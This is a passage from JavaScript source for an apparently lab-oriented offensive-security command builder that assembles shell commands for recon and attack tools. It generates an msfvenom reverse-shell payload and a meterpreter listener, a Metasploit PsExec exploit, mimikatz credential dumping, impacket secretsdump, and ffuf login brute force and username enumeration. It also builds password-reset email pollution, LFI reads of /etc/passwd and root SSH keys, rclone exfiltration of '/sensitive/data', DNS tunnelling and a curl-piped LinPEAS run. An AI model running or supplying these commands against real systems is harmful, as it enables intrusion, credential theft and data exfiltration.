                if (c.mode === 'psexec' && (!c.smbUser || !c.smbPass)) errors.push('PsExec needs SMB user + password.');
                if (c.mode === 'psexec' && !c.lhost) warnings.push('Set LHOST to your attacker VPN/tun IP.');
                warnings.push('Paste into msfconsole (or run the echo block to open it).');
                break;
            }
            case 'impacket': {
                if (!ip && !IP_RE.test(target)) errors.push('Impacket needs a target IP.');
                if (!String(c.username || '').trim() || !String(c.password || '').trim()) {
                    errors.push('Username and password required.');
                }
                warnings.push('Windows/SMB targets only — not for Linux SSH boxes.');
                break;
            }
            case 'linuxenum': {
                warnings.push('Run after you have a Linux shell on the target.');
                break;
            }
            case 'shodan': {
                if (!target) errors.push('Set a target IP or domain on the workspace.');
                if (c.mode === 'host' && target && !IP_RE.test(target)) errors.push('Host lookup requires an IP address.');
                if (c.mode === 'domain' && target && !DOMAIN_RE.test(target)) errors.push('Domain mode requires a valid domain.');
                if (c.mode === 'search' && !String(c.query || c.customQuery || '').trim()) errors.push('Search mode requires a Shodan query.');
                warnings.push('Requires Shodan CLI + `shodan init <API_KEY>`.');
                break;
            }
            case 'theharvester': {
                if (target && !DOMAIN_RE.test(target) && !domain) errors.push('theHarvester requires a domain.');
                if (!String(c.sources || '').trim()) errors.push('Select at least one source.');
                if (c.dnsBrute) warnings.push('DNS brute (-c) is active recon — not passive OSINT.');
                break;
            }
            case 'whois': {
                if (!target) errors.push('Enter a domain, IP, or ASN target.');
                if (c.mode === 'domain' && target && !DOMAIN_RE.test(target) && !/^AS?\d+$/i.test(target)) {
                    if (!DOMAIN_RE.test(target)) errors.push('Domain WHOIS requires a valid domain.');
                }
                if (c.mode === 'ip' && target && !IP_RE.test(target)) errors.push('IP WHOIS requires a valid IP.');
                break;
            }
            case 'censys': {
                if (c.mode === 'host' && target && !IP_RE.test(target)) errors.push('Censys host lookup requires an IP.');
                if (c.mode === 'search' && !String(c.query || c.customQuery || '').trim()) errors.push('Search mode requires a query.');
                warnings.push('Requires Censys API credentials.');
                break;
            }
            case 'maltego': {
                if (!target) errors.push('Set a target entity value.');
                warnings.push('GUI workflow — command is a reminder, not a CLI tool.');
                break;
            }
            case 'burp': {
                const scope = String(c.scopeUrl || target || '').trim();
                if (!scope) errors.push('Set a scope URL or target.');
                if (c.mode === 'spider') warnings.push('Spider is active-ish — use carefully on labs.');
                else warnings.push('Passive Burp scope helpers only.');
                break;
            }
            default:
                if (!target) errors.push('Set a target IP or domain on the workspace.');
        }

        return { valid: errors.length === 0, errors, warnings, target, config: c };
    }

    function buildCommand(toolId, config, targetIp, targetName) {
        const result = validate(toolId, config, targetIp, targetName);
        const c = result.config;
        const target = result.target;
        const domain = resolveDomain(targetIp, targetName, c) || target;
        const ip = String(targetIp || '').trim();
        const base = httpBase(targetIp, targetName, c);

        let cmd = '';

        switch (toolId) {
            // New Tools
            case 'msf':
            case 'cobaltstrike_weap':
            case 'cobaltstrike_inst':
            case 'cobaltstrike_c2':
            case 'mythic':
            case 'sliver':
            case 'set':
            case 'veil':
            case 'beef':
            case 'empire':
                cmd = `echo "Starting ${TOOL_META[toolId].label} framework..."`;
                break;
            case 'msfvenom':
                cmd = `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=eth0 LPORT=4444 -f exe > payload.exe`;
                break;
            case 'gophish':
                cmd = `echo "Launch GoPhish instance..."`;
                break;
            case 'smtp_relay':
                cmd = `swaks --to target@domain.com --from attacker@evil.com --server ${ip || 'smtp.server'}`;
                break;
            case 'mal_host':
                cmd = `python3 -m http.server 80`;
                break;
            case 'sqlmap':
                cmd = `sqlmap -u "${target}" --batch`;
                break;
            case 'burp_active':
                cmd = `echo "Use Burp Suite GUI for Active Scanning against ${target}"`;
                break;
            case 'lfi':
                cmd = `curl -s "${target}?file=../../../../etc/passwd"`;
                break;
            case 'netcat':
                cmd = `nc -lvnp 4444`;
                break;
            case 'rootkit':
                cmd = `echo "Deploying Rootkit/Persistence stub..."`;
                break;
            case 'meterpreter':
                cmd = `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST eth0; set LPORT 4444; exploit -j"`;
                break;
            case 'dnstunnel':
                cmd = `iodine -f -c -P secret 10.0.0.1 tunnel.domain.com`;
                break;
            case 'mimikatz':
                cmd = `mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"`;
                break;
            case 'rclone':
                cmd = `rclone copy /sensitive/data remote:bucket`;
                break;
            case 'encrypt':
                cmd = `echo "Simulating Impact/Encryption..."`;
                break;
            case 'dig': {
                if (c.mode === 'reverse') {
                    const addr = IP_RE.test(target) ? target : ip;
                    cmd = `dig -x ${addr}`;
                } else {
                    const ns = String(c.nameserver || (c.mode === 'axfr' ? ip : '')).trim();
                    const nsPart = ns ? `@${ns}` : '';
                    if (c.mode === 'axfr' || c.axfr) {
                        cmd = `dig AXFR ${domain} ${nsPart}`.replace(/\s+/g, ' ').trim();
                    } else {
                        const rec = (c.record && c.record !== 'ANY') ? c.record : 'ANY';
                        cmd = `dig ${domain} ${rec} ${nsPart}`.replace(/\s+/g, ' ').trim();
                    }
                }
                break;
            }
            case 'dnsenum': {
                const enumFlags = c.enumMode === 'enum' ? '--enum' : '';
                cmd = `dnsenum ${enumFlags} ${domain}`.replace(/\s+/g, ' ').trim();
                break;
            }
            case 'dnsrecon': {
                if (c.mode === 'brute') {
                    cmd = `dnsrecon -d ${domain} -t brt -D ${c.wordlist || WL_DNS}`;
                } else {
                    cmd = `dnsrecon -d ${domain}`;
                }
                break;
            }
            case 'subfinder': {
                const parts = ['subfinder', '-d', domain];
                if (c.silent) parts.push('-silent');
                cmd = parts.join(' ');
                break;
            }
            case 'amass': {
                if (c.mode === 'passive') cmd = `amass enum -passive -d ${domain}`;
                else cmd = `amass enum -d ${domain}`;
                break;
            }
            case 'sublist3r': {
                const parts = ['sublist3r', '-d', domain];
                if (c.bruteforce) {
                    parts.push('-b', '-t', String(c.threads || 50));
                }
                if (c.ports) parts.push('-p', c.ports);
                cmd = parts.join(' ');
                break;
            }
            case 'hosts': {
                const host = String(c.hostname || domain).trim();
                cmd = `sudo sh -c 'echo "${ip} ${host}" >> /etc/hosts'`;
                break;
            }
            case 'ffuf': {
                const vhostDomain = String(c.vhostBase || domain).trim();
                if (c.mode === 'vhost') {
                    const parts = [
                        'ffuf', '-w', c.wordlist || WL_DNS_NAME,
                        '-H', `"Host: FUZZ.${vhostDomain}"`,
                        '-u', base || `http://${ip}`,
                    ];
                    if (c.filterSize) parts.push('-fs', c.filterSize);
                    if (c.matchCode) parts.push('-mc', c.matchCode);
                    cmd = parts.join(' ');
                } else if (c.mode === 'dirs') {
                    const url = `${base}${c.path || '/FUZZ'}`.replace(/([^:])\/{2,}/g, '$1/');
                    const parts = ['ffuf', '-w', c.wordlist || WL_DIRS, '-u', url];
                    if (c.matchCode) parts.push('-mc', c.matchCode);
                    if (c.filterCode) parts.push('-fc', c.filterCode);
                    if (c.filterSize) parts.push('-fs', c.filterSize);
                    cmd = parts.join(' ');
                } else if (c.mode === 'user-enum') {
                    const url = `${base}${c.path || '/customers/signup'}`;
                    const parts = [
                        'ffuf', '-w', c.wordlist || WL_USERS,
                        '-X', 'POST',
                        '-d', '"username=FUZZ&email=x&password=x&cpassword=x"',
                        '-H', '"Content-Type: application/x-www-form-urlencoded"',
                        '-u', url,
                    ];
                    if (c.matchRegex) parts.push('-mr', `"${c.matchRegex}"`);
                    cmd = parts.join(' ');
                } else {
                    // brute
                    const url = `${base}${c.path || '/customers/login'}`;
                    const parts = [
                        'ffuf',
                        '-w', `${c.wordlist || WL_USERS}:W1,${c.passlist || WL_PASS}:W2`,
                        '-X', 'POST',
                        '-d', '"username=W1&password=W2"',
                        '-H', '"Content-Type: application/x-www-form-urlencoded"',
                        '-u', url,
                    ];
                    if (c.filterCode) parts.push('-fc', c.filterCode);
                    cmd = parts.join(' ');
                }
                break;
            }
            case 'curl': {
                if (c.mode === 'headers') {
                    cmd = `curl -I ${base}${c.path && c.path !== '/' ? c.path : ''}`;
                } else if (c.mode === 'cookie') {
                    cmd = `curl -H "Cookie: ${c.cookie || 'logged_in=true; admin=true'}" ${base}${c.path || '/cookie-test'}`;
                } else {
                    // reset-pollute
                    const emailQ = c.email || `${c.username}@${domain || 'target.thm'}`;
                    const attacker = c.attackerEmail || 'attacker@hacker.com';
                    const url = `${base}${c.path || '/customers/reset'}?email=${emailQ}`;
                    cmd = `curl '${url}' -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=${c.username}&email=${attacker}'`;
                }
                break;
            }
            case 'lfi': {
                const param = c.param || 'file';
                const filePath = `${c.traversal || ''}${c.path}`;
                const url = `${base}?${param}=${encodeURIComponent(filePath)}`;
                cmd = `curl -s "${url}"`;
                break;
            }
            case 'msf': {
                if (c.mode === 'db-setup') {
                    cmd = [
                        'sudo systemctl start postgresql',
                        'sudo -u postgres msfdb init',
                        'msfconsole -q -x "db_status; workspace -a lab; workspace lab"',
                    ].join('\r');
                } else if (c.mode === 'aux') {
                    cmd = [
                        `msfconsole -q -x "use ${c.module}; set RHOSTS ${ip || target}; set RPORT ${c.rport || 80}; run; exit"`,
                    ].join('\r');
                } else {
                    // psexec
                    cmd = [
                        `msfconsole -q -x "use exploit/windows/smb/psexec; set RHOSTS ${ip || target}; set SMBUser ${c.smbUser}; set SMBPass ${c.smbPass}; set payload windows/x64/meterpreter/reverse_tcp; set LHOST ${c.lhost || 'ATTACKER_IP'}; set LPORT ${c.lport || 4444}; exploit"`,
                    ].join('\r');
                }
                break;
            }
            case 'impacket': {
                const auth = `"${c.username}":${c.password}@${ip || target}`;
                if (c.mode === 'secretsdump') cmd = `impacket-secretsdump ${auth}`;
                else if (c.mode === 'psexec') cmd = `impacket-psexec ${auth}`;
                else cmd = `impacket-smbexec ${auth}`;
                break;
            }
            case 'linuxenum': {
                if (c.mode === 'linpeas') {
                    cmd = [
                        '# Download & run LinPEAS on the TARGET Linux shell',
                        'curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh',
                    ].join('\r');
                } else {
                    cmd = [
                        'id; hostname; uname -a',
                        'sudo -l 2>/dev/null',
                        'cat /etc/passwd | head',
                        'ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null',
                    ].join('\r');
                }
                break;
            }
            case 'shodan': {
                if (c.mode === 'host') {
                    cmd = `shodan host ${target}`;
                } else if (c.mode === 'domain') {
                    const flags = c.history ? '--history' : '';
                    cmd = `shodan domain ${flags} ${target}`.replace(/\s+/g, ' ').trim();
                } else {
                    const q = String(c.customQuery || c.query || '').trim();
                    cmd = `shodan search --fields ip_str,port,hostnames,org ${q.includes(' ') ? `"${q}"` : q}`;
                }
                break;
            }
            case 'theharvester': {
                const parts = ['theHarvester', '-d', domain || target, '-b', c.sources, '-l', String(c.limit || 100)];
                if (c.dnsLookup) parts.push('-n');
                if (c.dnsBrute) parts.push('-c');
                cmd = parts.join(' ');
                break;
            }
            case 'whois': {
                const parts = ['whois'];
                if (c.showRaw) parts.push('-a');
                if (c.followReferrals && c.mode === 'domain') parts.push('-H');
                if (c.mode === 'asn' && !/^AS/i.test(target)) parts.push('AS' + target.replace(/\D/g, ''));
                else parts.push(target);
                cmd = parts.join(' ');
                break;
            }
            case 'censys': {
                if (c.mode === 'host') {
                    cmd = `censys search "ip:${target}" --fields ${c.fields || 'services'} --pages ${c.pages || 1}`;
                } else if (c.mode === 'certs') {
                    const q = DOMAIN_RE.test(target) ? `names:${target}` : `parsed.subject.common_name:${target}`;
                    cmd = `censys search "${q}" --index certificates --pages ${c.pages || 1}`;
                } else {
                    const q = String(c.customQuery || c.query || '').trim();
                    cmd = `censys search ${q.includes(' ') ? `"${q}"` : q} --pages ${c.pages || 1}`;
                }
                break;
            }
            case 'maltego': {
                const entity = c.entity || 'domain';
                const transforms = String(c.transforms || '').split(',').filter(Boolean).join(', ');
                cmd = [
                    `# Maltego passive recon workflow`,
                    `# Entity: ${entity.toUpperCase()} = ${target}`,
                    `# Transforms (passive): ${transforms}`,
                    `# Depth: ${c.depth || 1} hop(s)`,
                    `echo "Open Maltego > New Graph > Add ${entity} '${target}' > Run: ${transforms}"`,
                ].join('\r');
                break;
            }
            case 'burp': {
                const scope = String(c.scopeUrl || target || '').trim();
                const sub = c.includeSubdomains ? ' (include subdomains)' : '';
                if (c.mode === 'passive') {
                    cmd = `echo "Burp scope: ${scope}${sub} — enable Spider with conservative settings only"`;
                } else {
                    cmd = `echo "Burp passive audit scope: ${scope} — Audit selected items, no active scan"`;
                }
                break;
            }
            default:
                cmd = `echo "Unknown tool: ${toolId}"`;
                break;
        }

        // Add automated webhook save for DEUS notebook
        // Skip for interactive/UI tools like burp, maltego, msf, hosts
        const skipWebhook = ['hosts', 'burp', 'maltego', 'msf'].includes(toolId);
        
        if (!skipWebhook && cmd) {
            const targetClean = String(targetIp || targetName || 'target').replace(/[^a-zA-Z0-9.-]/g, '_');
            const tmpFile = `/tmp/${toolId}_${targetClean}.txt`;
            const workspaceId = typeof currentTarget !== 'undefined' && currentTarget ? currentTarget.id : 'unknown';
            
            const webhookCmd = `; curl -s -X POST -H "Content-Type: text/plain" --data-binary @${tmpFile} "http://localhost:3001/api/notebook/auto-save?ws=${workspaceId}&tool=${toolId}" > /dev/null &`;
            
            cmd = `${cmd} | tee ${tmpFile}${webhookCmd}`;
        }
        
        return cmd;
    }

    function getPanelSchema(toolId) {
        const schemas = {
            dig: {
                title: 'dig · DNS Builder (THM/HTB)',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['records', 'Records · A/MX/NS/TXT/ANY'],
                            ['axfr-lab', 'AXFR · zone transfer vs lab DNS'],
                            ['reverse', 'Reverse · PTR from IP'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'query', title: 'Query', hint: 'Mutually exclusive modes', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['records', 'Standard records'],
                            ['axfr', 'Zone transfer (AXFR)'],
                            ['reverse', 'Reverse lookup'],
                        ]},
                        { type: 'select', key: 'record', label: 'Record type', options: [
                            ['ANY', 'ANY'], ['A', 'A'], ['AAAA', 'AAAA'], ['MX', 'MX'],
                            ['NS', 'NS'], ['TXT', 'TXT'], ['SOA', 'SOA'], ['AXFR', 'AXFR'],
                        ]},
                        { type: 'text', key: 'nameserver', label: 'Nameserver (@IP)', placeholder: 'Lab DNS IP (required for AXFR)' },
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'domain.htb / room.thm' },
                    ]},
                ],
            },
            dnsenum: {
                title: 'dnsenum Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['quick', 'Quick · enum via lab DNS'],
                            ['brute', 'Brute · SecLists subdomains'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Options', hint: 'Quick XOR Brute', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['quick', 'Quick (no wordlist)'],
                            ['brute', 'Bruteforce wordlist'],
                        ]},
                        { type: 'checkbox', key: 'useTargetDns', label: 'Use workspace IP as --dnsserver (HTB/THM lab)' },
                        { type: 'text', key: 'wordlist', label: 'Wordlist (-f)', placeholder: WL_DNS },
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'internal.domain.htb' },
                    ]},
                ],
            },
            dnsrecon: {
                title: 'dnsrecon Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['std', 'Standard recon'],
                            ['brute', 'Bruteforce (-t brt)'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Options', hint: 'Std XOR Brute', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['std', 'Standard'],
                            ['brute', 'Bruteforce'],
                        ]},
                        { type: 'text', key: 'wordlist', label: 'Wordlist (-D)', placeholder: WL_DNS },
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'example.com' },
                    ]},
                ],
            },
            subfinder: {
                title: 'subfinder Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Passive', fields: [
                        { type: 'preset', key: 'preset', options: [['passive', 'Passive silent'], ['custom', 'Custom']] },
                    ]},
                    { id: 'options', title: 'Options', hint: 'CLI', fields: [
                        { type: 'checkbox', key: 'silent', label: 'Silent (-silent)' },
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'example.com' },
                    ]},
                ],
            },
            amass: {
                title: 'Amass Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Passive XOR Active', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['passive', 'Passive only (-passive)'],
                            ['active', 'Active enum'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Mode', hint: 'Pick one', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['passive', 'Passive'],
                            ['active', 'Active'],
                        ]},
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'example.com' },
                    ]},
                ],
            },
            sublist3r: {
                title: 'Sublist3r Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'THM-style', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['basic', 'Basic · no brute'],
                            ['brute', 'Bruteforce · ports 80,443'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Options', hint: 'Brute optional', fields: [
                        { type: 'checkbox', key: 'bruteforce', label: 'Enable bruteforce (-b)' },
                        { type: 'text', key: 'threads', label: 'Threads (-t)', placeholder: '50' },
                        { type: 'text', key: 'ports', label: 'Ports (-p)', placeholder: '80,443' },
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'acmeitsupport.thm' },
                    ]},
                ],
            },
            hosts: {
                title: '/etc/hosts Helper (HTB)',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'After AXFR', fields: [
                        { type: 'preset', key: 'preset', options: [['add-host', 'Add hostname → workspace IP'], ['custom', 'Custom']] },
                    ]},
                    { id: 'options', title: 'Entry', hint: 'sudo', fields: [
                        { type: 'text', key: 'hostname', label: 'Hostname', placeholder: 'ftp.internal.inlanefreight.htb' },
                        { type: 'text', key: 'targetOverride', label: 'Unused (IP from workspace)', placeholder: '' },
                    ]},
                ],
            },
            ffuf: {
                title: 'ffuf Builder (THM/HTB)',
                sections: [
                    { id: 'profile', title: 'Attack Profile', hint: 'One mode at a time', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['vhost', 'VHost · Host: FUZZ.domain'],
                            ['dirs', 'Directories · /FUZZ'],
                            ['user-enum', 'Username enum · POST -mr'],
                            ['brute', 'Login brute · W1/W2 -fc'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Mode & Filters', hint: '-mc XOR -fc', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['vhost', 'Virtual hosts'],
                            ['dirs', 'Directories'],
                            ['user-enum', 'Username enumeration'],
                            ['brute', 'Credential brute force'],
                        ]},
                        { type: 'text', key: 'vhostBase', label: 'VHost base domain', placeholder: 'acmeitsupport.thm' },
                        { type: 'text', key: 'path', label: 'URL path', placeholder: '/customers/login or /FUZZ' },
                        { type: 'text', key: 'wordlist', label: 'Wordlist (-w)', placeholder: WL_DNS_NAME },
                        { type: 'text', key: 'passlist', label: 'Password list (brute)', placeholder: WL_PASS },
                        { type: 'text', key: 'filterSize', label: 'Filter size (-fs)', placeholder: '2395' },
                        { type: 'text', key: 'matchCode', label: 'Match code (-mc)', placeholder: '200' },
                        { type: 'text', key: 'filterCode', label: 'Filter code (-fc)', placeholder: '200' },
                        { type: 'text', key: 'matchRegex', label: 'Match regex (-mr)', placeholder: 'username already exists' },
                        { type: 'text', key: 'targetOverride', label: 'Base URL override', placeholder: 'http://10.10.10.10' },
                    ]},
                ],
            },
            curl: {
                title: 'curl Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'One mode', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['headers', 'Headers only (-I)'],
                            ['cookie', 'Cookie tamper test'],
                            ['reset-pollute', 'Password-reset email pollution'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Request', hint: 'Modes exclusive', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['headers', 'HEAD / headers'],
                            ['cookie', 'Cookie header'],
                            ['reset-pollute', 'Reset parameter pollution'],
                        ]},
                        { type: 'text', key: 'path', label: 'Path', placeholder: '/customers/reset' },
                        { type: 'text', key: 'port', label: 'Port (optional)', placeholder: '8080' },
                        { type: 'text', key: 'cookie', label: 'Cookie header', placeholder: 'logged_in=true; admin=true' },
                        { type: 'text', key: 'username', label: 'Username', placeholder: 'robert' },
                        { type: 'text', key: 'email', label: 'Original email (query)', placeholder: 'robert@acmeitsupport.thm' },
                        { type: 'text', key: 'attackerEmail', label: 'Attacker email (-d)', placeholder: 'you@customer.acmeitsupport.thm' },
                        { type: 'text', key: 'targetOverride', label: 'Base URL override', placeholder: 'http://10.10.10.10' },
                    ]},
                ],
            },
            lfi: {
                title: 'LFI · Local File Inclusion',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Linux XOR Windows paths', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['linux-passwd', 'Linux · /etc/passwd'],
                            ['linux-ssh', 'Linux · root id_rsa + traversal'],
                            ['win-boot', 'Windows · C:\\boot.ini'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Payload', hint: 'OS exclusive', fields: [
                        { type: 'select', key: 'os', label: 'Target OS', options: [
                            ['linux', 'Linux web root'],
                            ['windows', 'Windows web root'],
                        ]},
                        { type: 'text', key: 'param', label: 'Parameter', placeholder: 'file' },
                        { type: 'text', key: 'path', label: 'File path', placeholder: '/etc/passwd' },
                        { type: 'text', key: 'traversal', label: 'Traversal prefix', placeholder: '../../../../../../../../' },
                        { type: 'text', key: 'baseUrl', label: 'Base URL override', placeholder: 'http://webapp.thm/get.php' },
                        { type: 'text', key: 'targetOverride', label: 'Alt base URL', placeholder: '' },
                    ]},
                ],
            },
            msf: {
                title: 'Metasploit Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Lab helpers', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['db-setup', 'DB + workspace setup'],
                            ['http-version', 'Aux · HTTP version'],
                            ['smb-login', 'Aux · SMB login'],
                            ['psexec', 'Exploit · SMB PsExec'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Module Options', hint: 'Windows SMB ≠ Linux', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['db-setup', 'Database setup'],
                            ['aux', 'Auxiliary scanner'],
                            ['psexec', 'PsExec exploit'],
                        ]},
                        { type: 'text', key: 'module', label: 'Module path', placeholder: 'auxiliary/scanner/http/http_version' },
                        { type: 'text', key: 'rport', label: 'RPORT', placeholder: '80' },
                        { type: 'text', key: 'smbUser', label: 'SMBUser', placeholder: 'ballen' },
                        { type: 'text', key: 'smbPass', label: 'SMBPass', placeholder: 'Password1' },
                        { type: 'text', key: 'lhost', label: 'LHOST (attacker)', placeholder: '10.x.x.x' },
                        { type: 'text', key: 'lport', label: 'LPORT', placeholder: '4444' },
                    ]},
                ],
            },
            impacket: {
                title: 'Impacket Builder',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'Creds required', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['smbexec', 'smbexec · semi-interactive'],
                            ['secretsdump', 'secretsdump · NT hashes'],
                            ['psexec', 'psexec · SYSTEM shell'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Auth', hint: 'Windows/SMB only', fields: [
                        { type: 'select', key: 'mode', label: 'Tool', options: [
                            ['smbexec', 'impacket-smbexec'],
                            ['secretsdump', 'impacket-secretsdump'],
                            ['psexec', 'impacket-psexec'],
                        ]},
                        { type: 'text', key: 'username', label: 'Username', placeholder: 'administrator' },
                        { type: 'text', key: 'password', label: 'Password', placeholder: 'Passw0rd!' },
                        { type: 'text', key: 'targetOverride', label: 'IP override', placeholder: '10.10.10.10' },
                    ]},
                ],
            },
            linuxenum: {
                title: 'Linux Target Enumeration',
                sections: [
                    { id: 'profile', title: 'Profile', hint: 'On target shell', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['quick', 'Quick · id/uname/ss'],
                            ['full', 'Full cheatsheet block'],
                            ['linpeas', 'LinPEAS download+run'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Mode', hint: 'Linux target only', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['quick', 'Quick'],
                            ['full', 'Full'],
                            ['linpeas', 'LinPEAS'],
                        ]},
                    ]},
                ],
            },
            shodan: {
                title: 'Shodan OSINT Builder',
                sections: [
                    { id: 'profile', title: 'Scan Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['host-lookup', 'Host Lookup · ports, vulns, SSL'],
                            ['domain-info', 'Domain Info · subdomains, DNS history'],
                            ['search-exposed', 'Search · exposed services query'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'mode', title: 'Query Mode', hint: 'CLI target', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['host', 'Host lookup (IP)'],
                            ['domain', 'Domain info'],
                            ['search', 'Shodan search'],
                        ]},
                        { type: 'text', key: 'query', label: 'Search query', placeholder: 'port:443 org:"Example Corp"' },
                        { type: 'text', key: 'customQuery', label: 'Custom query override', placeholder: 'Optional full query' },
                        { type: 'checkbox', key: 'history', label: 'Include DNS history (-history)' },
                        { type: 'text', key: 'targetOverride', label: 'Override target', placeholder: 'Leave blank to use workspace target' },
                    ]},
                ],
            },
            maltego: {
                title: 'Maltego Transform Builder',
                sections: [
                    { id: 'profile', title: 'Transform Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['domain-passive', 'Domain · DNS, WHOIS, email'],
                            ['ip-passive', 'IP · reverse DNS, ports'],
                            ['person-osint', 'Person · social, email'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'entity', title: 'Entity & Transforms', hint: 'Passive only', fields: [
                        { type: 'select', key: 'entity', label: 'Entity type', options: [
                            ['domain', 'Domain'], ['ip', 'IPv4 Address'], ['person', 'Person'],
                            ['email', 'Email'], ['company', 'Company'],
                        ]},
                        { type: 'text', key: 'transforms', label: 'Transform chain', placeholder: 'dns,whois,email' },
                        { type: 'select', key: 'depth', label: 'Depth (hops)', options: [['1', '1 hop'], ['2', '2 hops'], ['3', '3 hops (slow)']] },
                        { type: 'text', key: 'targetOverride', label: 'Entity value override', placeholder: 'Domain, IP, or email' },
                    ]},
                ],
            },
            theharvester: {
                title: 'theHarvester Builder',
                sections: [
                    { id: 'profile', title: 'Harvest Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['quick', 'Quick · Google, Bing · 100'],
                            ['full', 'Full · multi-source · 500'],
                            ['email-hunt', 'Email hunt · LinkedIn, Hunter'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'sources', title: 'Sources & Limits', hint: 'Passive', fields: [
                        { type: 'text', key: 'sources', label: 'Sources (-b)', placeholder: 'google,bing,linkedin' },
                        { type: 'text', key: 'limit', label: 'Result limit (-l)', placeholder: '100' },
                        { type: 'checkbox', key: 'dnsLookup', label: 'DNS lookup (-n)' },
                        { type: 'checkbox', key: 'dnsBrute', label: 'DNS brute (-c) — active' },
                        { type: 'text', key: 'targetOverride', label: 'Domain override', placeholder: 'example.com' },
                    ]},
                ],
            },
            whois: {
                title: 'WHOIS Lookup Builder',
                sections: [
                    { id: 'profile', title: 'Lookup Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['domain', 'Domain registration'],
                            ['ip', 'IP allocation (RIPE/ARIN)'],
                            ['asn', 'ASN registration'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'options', title: 'Query Options', hint: 'Flags', fields: [
                        { type: 'select', key: 'mode', label: 'Lookup type', options: [
                            ['domain', 'Domain'], ['ip', 'IP address'], ['asn', 'ASN'],
                        ]},
                        { type: 'checkbox', key: 'followReferrals', label: 'Follow WHOIS referrals (-H)' },
                        { type: 'checkbox', key: 'showRaw', label: 'Verbose raw output (-a)' },
                        { type: 'text', key: 'targetOverride', label: 'Target override', placeholder: 'domain, IP, or AS15169' },
                    ]},
                ],
            },
            censys: {
                title: 'Censys Search Builder',
                sections: [
                    { id: 'profile', title: 'Search Profile', hint: 'Presets', fields: [
                        { type: 'preset', key: 'preset', options: [
                            ['host', 'Host · services on IP'],
                            ['certificates', 'Certificates · domain certs'],
                            ['search', 'Custom search query'],
                            ['custom', 'Custom'],
                        ]},
                    ]},
                    { id: 'query', title: 'Query & Pagination', hint: 'CLI', fields: [
                        { type: 'select', key: 'mode', label: 'Mode', options: [
                            ['host', 'Host (IP)'], ['certs', 'Certificates'], ['search', 'Search query'],
                        ]},
                        { type: 'text', key: 'query', label: 'Search query', placeholder: 'services.port:443' },
                        { type: 'text', key: 'customQuery', label: 'Custom query', placeholder: 'Full Censys query' },
                        { type: 'text', key: 'fields', label: 'Fields (--fields)', placeholder: 'services,location' },
                        { type: 'text', key: 'pages', label: 'Pages', placeholder: '1' },
                        { type: 'text', key: 'targetOverride', label: 'Target override', placeholder: 'IP or domain' },
                    ]},
                ],
            },
            burp: {
